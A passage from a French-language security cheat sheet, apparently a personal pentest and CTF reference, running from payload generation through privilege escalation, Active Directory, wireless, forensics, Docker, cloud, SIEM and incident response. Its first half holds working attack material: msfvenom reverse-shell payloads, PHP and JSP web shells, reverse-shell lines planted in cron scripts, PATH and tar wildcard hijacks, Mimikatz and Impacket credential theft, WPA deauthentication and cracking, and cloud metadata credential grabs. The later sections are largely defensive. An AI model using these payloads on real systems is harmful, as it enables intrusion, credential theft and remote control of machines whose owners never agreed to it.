# msfvenom : générer des payloads
msfvenom -p linux/x86/shell_reverse_tcp LHOST=IP LPORT=PORT -f elf > shell
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f exe > shell.exe
msfvenom -p php/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f raw > shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=IP LPORT=PORT -f raw > shell.jsp
msfvenom -p cmd/unix/reverse_python LHOST=IP LPORT=PORT     # One-liner Python
msfvenom --list payloads                                    # Liste tous les payloads
```

### Web shells

```php
<?php system($_GET['cmd']); ?>                          # PHP simple
<?php exec($_REQUEST['cmd'], $output); print_r($output); ?>  # Variante
```

```jsp
<%@ page import="java.util.*,java.io.*"%>
<% String cmd = request.getParameter("cmd");
   Process p = Runtime.getRuntime().exec(cmd);
   BufferedReader sI = new BufferedReader(new InputStreamReader(p.getInputStream()));
   String s = null;
   while((s = sI.readLine()) != null) { out.println(s); }
%>
```

---

## PrivEsc Linux

### Enumeration automatique

```bash
# Scripts d'enumeration
linpeas.sh                   # LinPEAS (le plus complet)
linenum.sh                   # Alternative classique
les.sh                       # Linux Exploit Suggester
linuxprivchecker.py          # Python-based

# Téléchargement et exécution
curl https://raw.githubusercontent.com/.../linpeas.sh | bash
wget URL -O linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh
```

### Enumeration manuelle

```bash
# Info système
uname -a                     # Version kernel (CVE potentielles)
cat /etc/os-release          # Distribution
cat /proc/version            # Kernel détaillé
hostname                     # Nom de la machine

# Qui suis-je et où je suis
whoami
id                           # Mes UID, GID et groupes
groups                       # Mes groupes
sudo -l                      # Ce que je peux faire en sudo (CRITIQUE)

# Variables d'environnement
env
echo $PATH                   # Le PATH peut être exploitable

# SUID binaires (PrivEsc classique)
find / -perm -u=s -type f 2>/dev/null
find / -perm -4000 2>/dev/null

# SGID binaires
find / -perm -g=s -type f 2>/dev/null
find / -perm -2000 2>/dev/null

# Fichiers writables par le world
find / -writable -type f 2>/dev/null | grep -v proc
find / -perm -222 -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null

# Cron jobs
cat /etc/crontab
ls -la /etc/cron.*
ls -la /var/spool/cron/

# Services qui tournent
ps aux
systemctl list-units --type=service

# Fichiers de config sensibles
cat /etc/passwd
cat /etc/shadow              # Ne marche que si je suis root ou ai accès
cat /etc/sudoers             # Idem
ls -la ~/.ssh                # Clés SSH
cat ~/.bash_history          # Historique
cat ~/.viminfo               # Historique vim

# Versions de logiciels (chercher des CVEs)
dpkg -l                      # Debian/Ubuntu
rpm -qa                      # Red Hat/CentOS
```

### GTFOBins (binaires SUID exploitables)

Si je trouve un binaire SUID dans la liste GTFOBins, je peux escalader. Exemples courants :

```bash
# find avec SUID
find . -exec /bin/sh -p \; -quit

# python avec SUID
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# vim avec SUID
vim -c ':!/bin/sh'

# nmap avec SUID (anciennes versions)
nmap --interactive
nmap> !sh

# less / more avec SUID
less /etc/profile
!/bin/sh

# bash avec SUID
bash -p

# awk avec SUID
awk 'BEGIN {system("/bin/sh -p")}'

# nano avec SUID
nano
^R^X reset; sh 1>&0 2>&0

# tar avec SUID
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

Réflexe : avec `find / -perm -4000 2>/dev/null`, croiser avec [gtfobins.github.io](https://gtfobins.github.io)

### sudo abuse

```bash
sudo -l                                      # Voir ce que je peux faire

# Si je peux exécuter quelque chose sans mdp (NOPASSWD)
# Croiser avec GTFOBins. Exemples :

sudo vim -c ':!/bin/sh'                      # Si vim est autorisé
sudo less /etc/hosts                         # Puis !sh
sudo find . -exec /bin/sh \; -quit           # Si find autorisé

# sudo -u#-1 ou -u#0 (bypass)
sudo -u#-1 commande                          # Anciens sudo CVE-2019-14287
```

### Cron job exploitation

```bash
# Voir tous les cron jobs
cat /etc/crontab
ls -la /etc/cron.daily/
ls -la /etc/cron.hourly/
ls -la /etc/cron.weekly/
crontab -l

# Si un script cron est writable par moi :
echo "bash -i >& /dev/tcp/IP/PORT 0>&1" >> /path/to/script.sh

# Si le PATH dans /etc/crontab inclut un dossier writable :
echo '#!/bin/bash' > /writable/binaire_nom
echo 'bash -i >& /dev/tcp/IP/PORT 0>&1' >> /writable/binaire_nom
chmod +x /writable/binaire_nom

# Surveiller les processus pour comprendre ce qui tourne (pspy)
./pspy64
```

### Kernel exploits

```bash
# Identifier la version
uname -a

# Chercher des exploits
searchsploit linux kernel X.X.X
# Exemples célèbres :
# CVE-2016-5195 : Dirty COW
# CVE-2017-1000112 : Linux net/packet/af_packet.c
# CVE-2022-0847 : Dirty Pipe
```

### Path hijacking

Si un programme appelle une commande sans chemin absolu et qu'il y a un dossier writable dans le PATH :

```bash
# Vérifier le PATH
echo $PATH
# Exemple : /tmp:/usr/bin:/bin

# Si /tmp est dans le PATH et un programme appelle "ls" sans chemin
echo '#!/bin/bash' > /tmp/ls
echo 'bash -i >& /dev/tcp/IP/PORT 0>&1' >> /tmp/ls
chmod +x /tmp/ls
# Quand le programme appelle "ls", il exécute mon faux ls
```

### Wildcards et shell expansion

Quand un script utilise des wildcards avec tar/chown/rsync, je peux injecter des options :

```bash
# Si un cron fait : tar -czf /backup.tar.gz *
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "bash -i >& /dev/tcp/IP/PORT 0>&1" > shell.sh
# Quand tar passe, il interprète mes "fichiers" comme des options
```

---

## PrivEsc Windows

### Enumeration

```powershell
# Infos système
systeminfo
hostname
whoami
whoami /priv                # Privilèges (chercher SeImpersonate, SeAssignPrimaryToken)
whoami /groups
net user                    # Liste les utilisateurs
net user nom_user           # Détails sur un utilisateur
net localgroup              # Liste les groupes
net localgroup administrators  # Membres du groupe admin
ipconfig /all               # Config réseau
netstat -ano                # Connexions
tasklist                    # Processus
tasklist /svc               # Services associés
sc query                    # Liste des services
```

### Scripts d'enumeration automatique

```powershell
# WinPEAS (équivalent de LinPEAS)
.\winPEASx64.exe

# PowerUp.ps1
Import-Module .\PowerUp.ps1
Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all
```

### Services exploitables

```powershell
# Services en cours
sc query state=all
sc qc nom_service           # Config d'un service

# Services avec permissions faibles
accesschk.exe -uwcqv "Authenticated Users" *
accesschk.exe -ucqv user *

# Si je peux modifier un service
sc config nom_service binpath= "C:\path\to\evil.exe"
sc start nom_service

# Binary path quoting (chemin avec espace non quoté)
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /v "C:\Windows"
# Si je vois : C:\Program Files\Some App\service.exe sans quotes
# Je peux mettre : C:\Program.exe ou C:\Program Files\Some.exe
```

### Registry exploits

```powershell
# AlwaysInstallElevated (rare mais critique)
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Si les deux retournent 1 :
msfvenom -p windows/adduser USER=hacked PASS=Password123 -f msi > evil.msi
msiexec /quiet /qn /i evil.msi

# Autoruns vulnérables
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
```

### Token impersonation

Si j'ai SeImpersonatePrivilege (souvent sur les comptes IIS, SQL Server) :

```bash
# JuicyPotato (Windows < Server 2019)
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -t * -c {CLSID}

# PrintSpoofer (Windows >= Server 2019)
PrintSpoofer.exe -i -c cmd.exe

# RoguePotato
RoguePotato.exe -r IP -e "cmd.exe" -l 9999
```

### Mimikatz (extraction de credentials)

```powershell
# Lancer en admin
mimikatz.exe

# Commands principales
privilege::debug             # Demander les privilèges de debug
sekurlsa::logonpasswords     # Dump des mots de passe en RAM
sekurlsa::tickets            # Dump des tickets Kerberos
sekurlsa::pth /user:admin /domain:DOMAIN /ntlm:HASH  # Pass-the-hash
lsadump::sam                 # Dump SAM (local accounts)
lsadump::secrets             # LSA secrets
lsadump::dcsync /user:DOMAIN\krbtgt   # DCSync sur DC
kerberos::list               # Lister mes tickets
kerberos::ptt ticket.kirbi   # Pass-the-ticket
crypto::certificates /export # Exporter certificats
```

### PowerSploit framework

```powershell
Import-Module .\PowerView.ps1
Get-NetUser
Get-NetGroup
Get-NetComputer
Get-NetDomain
Get-NetDomainController
Get-NetShare
Find-LocalAdminAccess         # Où je suis admin local
```

---

## Active Directory

### Reconnaissance AD

```powershell
# PowerView (PowerShell)
Get-NetDomain
Get-NetDomainController
Get-NetUser
Get-NetUser | select samaccountname,description
Get-NetUser -SPN              # Comptes avec SPN (cible Kerberoasting)
Get-NetGroup
Get-NetGroupMember "Domain Admins"
Get-NetComputer
Find-DomainUserLocation       # Où sont connectés les users
Find-LocalAdminAccess         # Où je suis admin local

# BloodHound (visualisation des chemins d'attaque)
SharpHound.exe -c all         # Collecter
SharpHound.ps1 -CollectionMethod All
# Puis charger les fichiers JSON dans BloodHound GUI
```

### Linux-side AD (avec un compte)

```bash
# Énumération
crackmapexec smb 10.10.10.0/24                          # Scan SMB d'un range
crackmapexec smb target -u user -p password             # Auth avec creds
crackmapexec smb target -u user -p password --shares    # Lister partages
crackmapexec smb target -u user -p password --users     # Lister users
crackmapexec smb target -u user -p password --groups    # Lister groupes
crackmapexec smb target -u user -p password --pass-pol  # Politique de mdp
crackmapexec winrm target -u user -p password           # Tester WinRM

# Impacket (suite indispensable)
GetUserSPNs.py DOMAIN/user:password -dc-ip IP -request  # Kerberoasting
GetNPUsers.py DOMAIN/ -usersfile users.txt -no-pass -dc-ip IP  # AS-REP Roasting
psexec.py DOMAIN/user:password@target                   # Exec à distance
wmiexec.py DOMAIN/user:password@target                  # Idem via WMI
smbexec.py DOMAIN/user:password@target                  # Idem via SMB
secretsdump.py DOMAIN/user:password@target              # Dump hashes (admin requis)
secretsdump.py -ntds NTDS.dit -system SYSTEM LOCAL      # Dump à partir de fichiers
GetADUsers.py DOMAIN/user:password -all -dc-ip IP       # Liste users
ldapsearch -x -h target -D "user@domain" -w password -b "DC=domain,DC=local"  # LDAP query

# Énumération LDAP
ldapdomaindump -u DOMAIN\\user -p password target
windapsearch -d DOMAIN -u user -p password --dc IP --users
```

### Kerberos attacks

```bash
# Kerberoasting (récupérer hashs des comptes avec SPN)
GetUserSPNs.py DOMAIN/user:password -request -dc-ip IP
# Puis cracker avec hashcat -m 13100

# AS-REP Roasting (comptes sans préauth)
GetNPUsers.py DOMAIN/ -usersfile users.txt -no-pass -dc-ip IP
# Puis cracker avec hashcat -m 18200

# Pass-the-Hash
psexec.py -hashes :NTLM_HASH DOMAIN/user@target

# Pass-the-Ticket (avec .ccache)
export KRB5CCNAME=ticket.ccache
psexec.py -k -no-pass DOMAIN/user@target

# Golden Ticket (avec hash krbtgt)
ticketer.py -nthash KRBTGT_HASH -domain-sid DOMAIN_SID -domain DOMAIN admin

# Silver Ticket (service spécifique)
ticketer.py -nthash SERVICE_HASH -domain-sid SID -domain DOMAIN -spn cifs/server.domain admin

# DCSync (synchroniser comme un DC)
secretsdump.py DOMAIN/user:password@DC
# Avec mimikatz : lsadump::dcsync /user:DOMAIN\krbtgt
```

### SMB

```bash
smbclient -L //target                  # Lister partages anonyme
smbclient -L //target -U user          # Avec un user
smbclient //target/share -U user       # Connexion à un partage
smbmap -H target                       # Énum partages
smbmap -H target -u user -p password   # Avec creds
smbmap -H target -u user -p password -r share  # Lister contenu

# Énumération SMB
enum4linux target
enum4linux -a target                   # Tout
enum4linux-ng target                   # Version améliorée
nmap --script smb-enum-shares target
nmap --script smb-enum-users target
nmap --script smb-vuln-* target        # Vulnérabilités SMB

# Mount SMB
mount -t cifs //target/share /mnt/smb -o username=user,password=pass

# Responder (capture de hashs NetNTLMv2)
responder -I eth0 -wrf
```

---

## Wireless

### Reconnaissance

```bash
iwconfig                     # Voir interfaces wifi
iwlist scan                  # Scanner les réseaux
airmon-ng start wlan0        # Mettre en monitor mode (devient wlan0mon)
airmon-ng check kill         # Tuer les processus qui interfèrent
airodump-ng wlan0mon         # Scanner les réseaux et clients
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon  # Cibler un AP
```

### Capture du handshake WPA

```bash
# Lancer la capture
airodump-ng -c 6 --bssid BSSID -w capture wlan0mon

# Forcer un client à se reconnecter (déauth)
aireplay-ng -0 5 -a BSSID -c CLIENT_MAC wlan0mon

# Une fois le handshake capturé, cracker
aircrack-ng -w wordlist.txt capture.cap

# Avec hashcat (plus rapide)
hcxpcapngtool -o hash.hc22000 capture.cap
hashcat -m 22000 hash.hc22000 wordlist.txt
```

### WPS

```bash
wash -i wlan0mon             # Trouver des APs avec WPS activé
reaver -i wlan0mon -b BSSID -vv  # Brute force PIN WPS
bully -b BSSID -c 6 wlan0mon # Alternative à reaver
```

### Evil twin / fake AP

```bash
airbase-ng -e "FreeWifi" -c 6 wlan0mon  # Créer un faux AP
hostapd-wpe                  # Variante avec capture creds
fluxion                      # Suite automatisée d'attaques
wifiphisher                  # Phishing wifi
```

---

## Forensique

### Identification de fichiers

```bash
file fichier                 # Type de fichier
file -b fichier              # Brief (sans nom)
identify image.jpg           # ImageMagick : infos image
exiftool image.jpg           # Métadonnées exhaustives
exiftool -all= image.jpg     # Supprimer les métadonnées
exiftool image.jpg -GPSPosition  # GPS specific
mediainfo video.mp4          # Métadonnées vidéo/audio
```

### Analyse de chaînes et binaires

```bash
strings fichier              # Extraire les chaînes ASCII
strings -el fichier          # UTF-16 little endian
strings -n 8 fichier         # Min 8 caractères
hexdump fichier              # Dump hex
hexdump -C fichier           # Avec ASCII à droite
xxd fichier                  # Dump hex (alternative)
xxd -r dump.hex fichier      # Inverse : reconstruire le fichier
od -c fichier                # Octal dump avec chars
od -x fichier                # Hex dump
```

### Analyse de binaires (exécutables)

```bash
# Linux ELF
readelf -h binaire           # Header ELF
readelf -S binaire           # Sections
readelf -s binaire           # Symboles
nm binaire                   # Symboles (autre format)
objdump -d binaire           # Disassemble
objdump -M intel -d binaire  # Syntaxe Intel
ldd binaire                  # Bibliothèques liées
ltrace binaire               # Trace des appels de lib
strace binaire               # Trace des appels système

# Windows PE
peframe binaire.exe          # Analyse PE
PEview                       # GUI
CFF Explorer                 # GUI alternative
pestudio                     # Analyse statique
```

### Carving et récupération

```bash
binwalk fichier              # Détecter contenu caché
binwalk -e fichier           # Extraire tout
binwalk -B fichier           # Signatures détectées
foremost -i fichier -o out   # File carving
photorec                     # Récupérer fichiers supprimés
testdisk                     # Récupérer partitions
scalpel                      # File carving alternative
```

### Forensique de mémoire

```bash
# Volatility 3 (moderne)
vol -f memdump.raw windows.info
vol -f memdump.raw windows.pslist
vol -f memdump.raw windows.pstree
vol -f memdump.raw windows.cmdline
vol -f memdump.raw windows.netstat
vol -f memdump.raw windows.hashdump
vol -f memdump.raw windows.dlllist
vol -f memdump.raw windows.handles
vol -f memdump.raw windows.malfind     # Recherche d'injections
vol -f memdump.raw windows.dumpfiles --pid PID

# Volatility 2 (legacy mais beaucoup de tutos)
volatility -f memdump.raw imageinfo
volatility -f memdump.raw --profile=Win10x64 pslist
volatility -f memdump.raw --profile=Win10x64 pstree
volatility -f memdump.raw --profile=Win10x64 hashdump
volatility -f memdump.raw --profile=Win10x64 mimikatz
volatility -f memdump.raw --profile=Win10x64 procdump -p PID
volatility -f memdump.raw --profile=Win10x64 cmdscan
volatility -f memdump.raw --profile=Win10x64 consoles
volatility -f memdump.raw --profile=Win10x64 connections
volatility -f memdump.raw --profile=Win10x64 sockets
```

### Disk forensics

```bash
# Autopsy (GUI), basé sur The Sleuth Kit
autopsy                      # Lancer

# The Sleuth Kit (CLI)
mmls image.dd                # Lister les partitions
fls -o offset image.dd       # Lister les fichiers d'une partition
icat -o offset image.dd inode > recovered_file  # Récupérer un fichier

# dd / dcfldd pour faire des images
dd if=/dev/sda of=image.dd bs=4M status=progress
dcfldd if=/dev/sda of=image.dd hash=sha256 hashlog=hash.txt
```

### Analyse de logs

```bash
# Logs Linux importants
/var/log/auth.log            # Authentification
/var/log/syslog              # System
/var/log/kern.log            # Kernel
/var/log/apache2/access.log  # Apache
/var/log/nginx/access.log    # Nginx
/var/log/wtmp                # Connexions (binaire, use last)

# Parse logs
last                         # Dernières connexions
last -F                      # Avec date complète
lastb                        # Tentatives échouées
journalctl -u service        # Logs d'un service systemd
journalctl --since "1 hour ago"  # Récent
journalctl -p err            # Erreurs seulement

# Logs Windows
wevtutil qe Security /c:10   # 10 derniers Security events
Get-EventLog -LogName Security -Newest 100  # PowerShell
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4624}  # Logons spécifiques
```

### Network forensics (pcap analysis)

```bash
# Wireshark CLI (tshark)
tshark -r capture.pcap                       # Lire un pcap
tshark -r capture.pcap -Y "http"             # Filtrer HTTP
tshark -r capture.pcap -Y "ip.addr==1.2.3.4" # Filtrer par IP
tshark -r capture.pcap -T fields -e ip.src -e ip.dst -e http.host
tshark -r capture.pcap -z conv,ip            # Stats conversations
tshark -r capture.pcap -z http,tree          # Stats HTTP
tshark -r capture.pcap --export-objects http,out  # Extraire fichiers HTTP

# tcpdump
tcpdump -r capture.pcap
tcpdump -r capture.pcap -A                   # Avec ASCII
tcpdump -r capture.pcap 'tcp port 80'

# NetworkMiner (GUI, très efficace)
networkminer                 # Extraction automatique

# Suricata / Snort (IDS analyse)
suricata -r capture.pcap -l output/
snort -r capture.pcap
```

---

## Cryptographie

### OpenSSL (le couteau suisse)

```bash
# Hashes
echo -n "texte" | openssl md5
echo -n "texte" | openssl sha256
openssl dgst -sha256 fichier
openssl dgst -sha512 fichier

# Encodage
echo -n "texte" | openssl base64
echo "dGV4dGU=" | openssl base64 -d
echo -n "texte" | xxd                         # En hex
xxd -r -p < hex_file > binary_file            # Hex vers binaire

# Chiffrement symétrique
openssl enc -aes-256-cbc -in plain -out cipher -k password
openssl enc -aes-256-cbc -d -in cipher -out plain -k password
openssl enc -aes-256-cbc -salt -in plain -out cipher.enc

# Génération de clés
openssl rand -hex 32                          # 32 bytes random en hex
openssl rand -base64 32                       # En base64
openssl genrsa -out private.pem 4096          # RSA 4096
openssl ec -in key.pem -pubout -out pub.pem   # Extraire pub key
openssl rsa -in private.pem -pubout -out public.pem

# Certificats
openssl req -new -x509 -days 365 -nodes -out cert.pem -keyout key.pem
openssl x509 -in cert.pem -text -noout        # Lire un cert
openssl x509 -in cert.pem -fingerprint -noout
openssl s_client -connect target:443          # Tester un serveur TLS
openssl s_client -connect target:443 -servername target  # Avec SNI

# Convertir formats
openssl x509 -in cert.crt -out cert.pem -outform PEM
openssl pkcs12 -in cert.pfx -out cert.pem -nodes
openssl rsa -in private.pem -out private.der -outform DER

# Signature
openssl dgst -sha256 -sign private.pem -out signature.bin fichier
openssl dgst -sha256 -verify public.pem -signature signature.bin fichier
```

### GPG (PGP)

```bash
gpg --gen-key                             # Générer une paire de clés
gpg --list-keys                           # Lister mes clés publiques
gpg --list-secret-keys                    # Lister mes clés privées
gpg --export -a "User" > public.asc       # Exporter ma clé publique
gpg --export-secret-keys -a > private.asc # Exporter ma clé privée
gpg --import key.asc                      # Importer une clé
gpg --encrypt -r dest@email.com fichier   # Chiffrer pour quelqu'un
gpg --decrypt fichier.gpg                 # Déchiffrer
gpg --sign fichier                        # Signer
gpg --verify fichier.sig fichier          # Vérifier
gpg --armor --detach-sign fichier         # Signature détachée
gpg --symmetric fichier                   # Chiffrement symétrique (mot de passe)
```

### Encodages

```bash
# Base64
echo "test" | base64                # Encoder
echo "dGVzdAo=" | base64 -d         # Décoder

# Base32
echo "test" | base32

# URL encoding
echo "hello world" | python3 -c "import sys,urllib.parse;print(urllib.parse.quote(sys.stdin.read()))"

# HTML entities
echo "<script>" | python3 -c "import sys,html;print(html.escape(sys.stdin.read()))"

# ROT13 (juste pour le challenge)
echo "test" | tr 'A-Za-z' 'N-ZA-Mn-za-m'

# Caesar avec décalage X
echo "test" | tr 'a-z' 'd-za-c'     # Décalage de 3

# Hexa
echo -n "test" | xxd -p             # 74657374
echo "74657374" | xxd -r -p         # test
```

### CyberChef (outil web mais à connaître)

CyberChef est un site web où je peux chaîner des opérations crypto/encodage. C'est ma référence quand je tombe sur du texte chiffré inconnu.

---

## Stéganographie

```bash
# Détection
binwalk image.png            # Cherche des fichiers cachés
binwalk -e image.png         # Extrait
foremost image.png           # Idem
file image.png               # Type réel
exiftool image.png           # Métadonnées

# steghide (cache dans des images JPG/BMP/audio)
steghide info fichier.jpg
steghide extract -sf fichier.jpg -p password
steghide embed -cf cover.jpg -ef secret.txt -p password

# stegsolve (Java, pour les CTF)
java -jar stegsolve.jar      # Analyser les bit planes

# zsteg (PNG et BMP)
zsteg image.png              # Détection automatique
zsteg -a image.png           # Toutes les options
zsteg -e b1,rgb,lsb,xy image.png  # Extraire un canal spécifique

# StegoVeritas
stegoveritas fichier.png

# Outils audio
audacity                     # Analyser spectrogramme
sonic-visualiser             # Idem
DeepSound                    # Stégo audio

# Tester un mot de passe brute force
stegcracker fichier.jpg wordlist.txt

# QR codes
zbarimg qrcode.png           # Lire un QR code
```

---

## Containers

### Docker

```bash
docker --version                       # Version
docker info                            # Infos sur l'instance
docker ps                              # Conteneurs en cours
docker ps -a                           # Tous les conteneurs
docker images                          # Images locales
docker pull image:tag                  # Télécharger
docker run -d --name nom image         # Lancer en background
docker run -it image bash              # Interactif avec bash
docker run -p 8080:80 image            # Port forwarding
docker run -v /host:/cont image        # Monter un volume
docker run -e VAR=value image          # Variable d'env
docker run --rm image                  # Supprimer à la sortie
docker exec -it nom bash               # Entrer dans un conteneur
docker logs nom                        # Logs
docker logs -f nom                     # Suivre les logs
docker stop nom                        # Arrêter (SIGTERM puis SIGKILL)
docker start nom                       # Redémarrer
docker restart nom                     # Restart
docker rm nom                          # Supprimer
docker rm -f nom                       # Forcer
docker rmi image                       # Supprimer image
docker network ls                      # Réseaux
docker network create reseau           # Créer un réseau
docker volume ls                       # Volumes
docker system prune                    # Nettoyer tout l'inutilisé
docker system df                       # Espace utilisé
docker stats                           # Stats temps réel
docker inspect nom                     # Toutes les infos
docker top nom                         # Processus dans le conteneur
docker cp fichier nom:/path            # Copier dans le conteneur
docker cp nom:/path fichier            # Copier depuis
docker commit nom image:tag            # Sauvegarder en image
docker tag image:old image:new         # Renommer
docker push image                      # Pousser sur registry
docker login                           # S'authentifier sur Docker Hub
docker build -t nom .                  # Builder depuis Dockerfile
docker history image                   # Historique des layers
```

### Docker Compose

```bash
docker compose up                      # Démarrer
docker compose up -d                   # Détaché (background)
docker compose down                    # Arrêter et supprimer
docker compose down -v                 # Avec les volumes
docker compose ps                      # État
docker compose logs                    # Logs
docker compose logs -f service         # Suivre un service
docker compose restart service         # Redémarrer un service
docker compose exec service bash       # Exécuter dans un service
docker compose build                   # Builder les images
docker compose pull                    # Mettre à jour les images
```

### Docker Swarm

```bash
docker swarm init --advertise-addr IP  # Initialiser
docker swarm join --token TOKEN IP     # Rejoindre
docker swarm leave                     # Quitter
docker node ls                         # Lister les nœuds
docker service create --name nom img   # Créer un service
docker service ls                      # Lister services
docker service ps nom                  # Tasks d'un service
docker service update --replicas 5 nom # Scaler
docker service rm nom                  # Supprimer
docker stack deploy -c compose.yml app # Déployer une stack
docker stack ls
docker stack ps app
docker stack rm app
docker secret create nom -             # Créer un secret depuis stdin
docker secret ls
echo "secret" | docker secret create nom -
```

### Sécurité containers

```bash
# Trivy : scanner de vulnérabilités
trivy image nom:tag                    # Scanner image
trivy fs .                             # Scanner filesystem
trivy fs --severity HIGH,CRITICAL .    # Filtrer
trivy config Dockerfile                # Scanner config

# Hadolint : linter Dockerfile
hadolint Dockerfile

# Docker bench (CIS benchmark)
docker run -it --net host --pid host --cap-add audit_control \
  -v /var/lib:/var/lib -v /var/run/docker.sock:/var/run/docker.sock \
  docker/docker-bench-security

# Détection runtime
falco                                  # Détection d'anomalies runtime

# Container escape detection
amicontained                           # Suis-je dans un conteneur ?
```

---

## Cloud

### AWS CLI

```bash
aws configure                          # Configurer creds
aws sts get-caller-identity            # Qui suis-je
aws s3 ls                              # Lister les buckets
aws s3 ls s3://bucket                  # Contenu d'un bucket
aws s3 cp fichier s3://bucket/         # Upload
aws s3 cp s3://bucket/file .           # Download
aws s3 sync . s3://bucket              # Sync
aws ec2 describe-instances             # Instances EC2
aws ec2 describe-security-groups       # Security groups
aws iam list-users                     # Utilisateurs IAM
aws iam list-policies                  # Policies
aws iam get-user                       # Mon user
aws iam list-attached-user-policies --user-name nom
aws lambda list-functions              # Lambda
aws rds describe-db-instances          # RDS
aws cloudtrail describe-trails         # CloudTrail
```

### Audit cloud (Prowler, ScoutSuite)

```bash
# Prowler (audit AWS, Azure, GCP)
prowler aws                            # Audit complet AWS
prowler aws -c iam_user_no_mfa         # Check spécifique
prowler azure
prowler gcp

# ScoutSuite (alternative)
scout aws
scout azure --cli
scout gcp --user-account

# CloudSploit
cloudsploit scan

# Pacu (offensive AWS)
pacu                                   # Framework offensif
```

### Azure CLI

```bash
az login
az account list                        # Comptes
az resource list                       # Toutes les ressources
az vm list                             # VMs
az network nsg list                    # Network Security Groups
az ad user list                        # Users Azure AD
az role assignment list                # Assignations de rôles
```

### Cloud metadata (server-side)

Sur une instance compromise, je peux récupérer les credentials :

```bash
# AWS
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

# Azure
curl -H "Metadata: true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

# GCP
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/

# Kubernetes
curl http://localhost:10255/pods
curl https://kubernetes.default.svc/api/v1/namespaces -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" --insecure
```

---

## SIEM

### Splunk SPL (Search Processing Language)

```spl
index=main                                    # Tout l'index main
index=main host=server1                       # Filtrer par host
index=main "error"                            # Chercher mot-clé
index=main | head 100                         # 100 premiers
index=main | stats count by source            # Compter par source
index=main | timechart count                  # Sur le temps
index=main | top user                         # Top utilisateurs
index=main user=admin action=login            # Logins admin
index=main | rex "ip=(?<ip>\d+\.\d+\.\d+\.\d+)"  # Extraire IP avec regex
index=main | eval risk=if(failed_count>5,"high","low")  # Conditions
index=main | join user [search index=hr]      # Join entre indexes
```

### Elastic / Kibana KQL

```
host.name : "server1"
host.name : "server1" and event.action : "logon"
host.name : ("server1" or "server2")
NOT user.name : "admin"
process.name : *.exe
@timestamp >= "2025-01-01"
event.code : "4625" and source.ip : "192.168.*"
```

### Wazuh

```bash
# Server-side
/var/ossec/bin/agent_control -l           # Lister agents
/var/ossec/bin/agent_control -i ID        # Infos sur un agent
tail -f /var/ossec/logs/alerts/alerts.log # Alertes en temps réel
tail -f /var/ossec/logs/archives/archives.log  # Tous les events

# Configuration
/var/ossec/etc/ossec.conf                 # Config manager
/var/ossec/etc/shared/agent.conf          # Config agents
/var/ossec/rules/                         # Règles
/var/ossec/etc/decoders/                  # Décodeurs
```

### Sigma rules (format universel)

```yaml
title: Suspicious PowerShell Download
status: experimental
description: Detects suspicious PS download
logsource:
  product: windows
  service: powershell
detection:
  selection:
    EventID: 4104
    ScriptBlockText|contains:
      - 'New-Object Net.WebClient'
      - 'DownloadString'
  condition: selection
falsepositives:
  - Admin scripts
level: high
```

Conversion :
```bash
sigmac -t splunk rule.yml          # Vers Splunk
sigmac -t elasticsearch rule.yml   # Vers ELK
sigmac -t qradar rule.yml          # Vers QRadar
```

---

## Email security

### Vérification SPF / DKIM / DMARC

```bash
# SPF
dig +short example.com TXT | grep spf
# Exemple : "v=spf1 include:_spf.google.com -all"

# DMARC
dig +short _dmarc.example.com TXT
# Exemple : "v=DMARC1; p=reject; rua=mailto:dmarc@example.com"

# DKIM (nom du selector dépend de l'expéditeur)
dig +short selector._domainkey.example.com TXT

# MX records
dig +short example.com MX

# Outils en ligne
# mxtoolbox.com : vérification complète
# dmarcian.com : analyse DMARC
```

### Analyse d'email

```bash
# Headers email (raw)
# Dans Gmail : "Show original"
# Dans Outlook : View Source

# Analyser un .eml
cat email.eml | grep -i "received:"          # Chaîne de transit
cat email.eml | grep -i "authentication-results"  # Résultats SPF/DKIM/DMARC
cat email.eml | grep -i "return-path"
cat email.eml | mailsplit                    # Découper en parties
mhonarc email.eml                            # Convertir en HTML

# emldump (extraire pièces jointes)
emldump.py email.eml
emldump.py email.eml -s 1 -d > attachment.bin

# msgconvert (Outlook .msg vers .eml)
msgconvert email.msg
```

### Phishing simulation

```bash
# GoPhish (framework de phishing pour des tests autorisés)
./gophish                                    # Démarrer
# Interface web sur https://localhost:3333
# Créer campagnes : sending profile, landing page, templates

# Évaluation phishing
PhishTool                                    # Analyse de mails suspects
PhishFinder
URLScan.io                                   # Analyser URL en sandbox
```

### Outils d'analyse de pièces jointes malveillantes

```bash
oletools                                     # Analyse documents Office
olevba document.doc                          # Analyser macros
olevba --decode document.doc                 # Décoder le code obfusqué
oleobj document.doc                          # Extraire les objets OLE
oledump.py document.doc                      # Lister les streams

# PDF
pdf-parser.py document.pdf                   # Analyser structure PDF
pdfid.py document.pdf                        # Détecter contenu suspect
peepdf document.pdf                          # Interactive PDF analysis

# Sandboxes
cuckoo                                       # Local sandbox
joeSandbox                                   # Cloud
any.run                                      # Cloud interactive
hybrid-analysis.com                          # Cloud
```

---

## Incident response

### Triage initial

```bash
# Sur la machine compromise (Linux)
w                                            # Qui est connecté
who                                          # Idem
last                                         # Connexions récentes
lastb                                        # Tentatives échouées
ps auxf                                      # Tous les processus en arbre
